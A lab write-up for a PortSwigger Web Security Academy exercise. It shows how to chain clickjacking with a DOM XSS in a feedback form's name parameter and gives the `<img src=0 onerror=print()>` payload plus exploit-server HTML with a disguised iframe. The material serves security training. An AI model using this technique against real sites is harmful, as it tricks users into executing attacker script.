---
title: "Clickjacking to Trigger DOM XSS | PortSwigger"
description: >-
  Clickjacking to Trigger DOM XSS notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Clickjacking to Trigger DOM XSS

### Exploiting Clickjacking Vulnerability to Trigger DOM-based XSS

{% embed URL="https://portswigger.net/web-security/clickjacking/lab-exploiting-to-trigger-dom-based-XSS" %}

#### Objective

Trim a user to click on a button ("Click Me") embedded in an iframe to run the `print()` function via a click triggered XSS vulnerability.

<figure><img src="../../.gitbook/assets/image (346).png" alt=""><figcaption></figcaption></figure>

#### Context / Observations

* The **feedback** form has a `name` parameter that is vulnerable to an XSS DOM (the JavaScript payload runs when the image fails and invokes the desired function).
* Example of payload detected: `&name=<img src=0 onerror=print()>`.

```html
<img src=0 onerror=alert(0)>
```

<figure><img src="../../.gitbook/assets/image (347).png" alt=""><figcaption></figcaption></figure>

* Other useful parameters to pre-fill the form in the frame: `email`, `subject`, `message`.

#### Payload Used

To trigger `print()` via vulnerability in `name`:

```html
<img src=0 onerror=print()>
```

<figure><img src="../../.gitbook/assets/image (348).png" alt=""><figcaption></figcaption></figure>

* Include a `<iframe>` pointing to the `/feedback` vulnerable page with pre-filled parameters (`name`, `email`, `subject`, `message`) containing the XSS payload.

```
?name=jordan&email=hello@jord4n.pro&subject=hacked&message=hack
```

<figure><img src="../../.gitbook/assets/image (350).png" alt=""><figcaption></figcaption></figure>

1. Make the frame almost invisible (very low opacity) and superimpose a lure above it, positioned so that the click of the victim reaches the "Click Me" button inside the frame.
2. When the victim clicks on the lure, the click is transmitted to the frame and the XSS DOM is triggered — here `print()` is called.

#### Example Code to Host on the Exploit Server

```html
<style>
iframe{
width: 1000px;
height:900px;
}
div{
position: relative;
top: 830px;
left: 80px;
}
</style>
<div>Click</div>
<iframe src="https://0a6200db035e811c815e804300ac0083.web-security-academy.net/feedback?name=%3Cimg%20src=0%20onerror=print()%3E&email=hello@jord4n.pro&subject=hacked&message=hack"</iframe>
```

<figure><img src="../../.gitbook/assets/image (351).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (353).png" alt=""><figcaption></figcaption></figure>
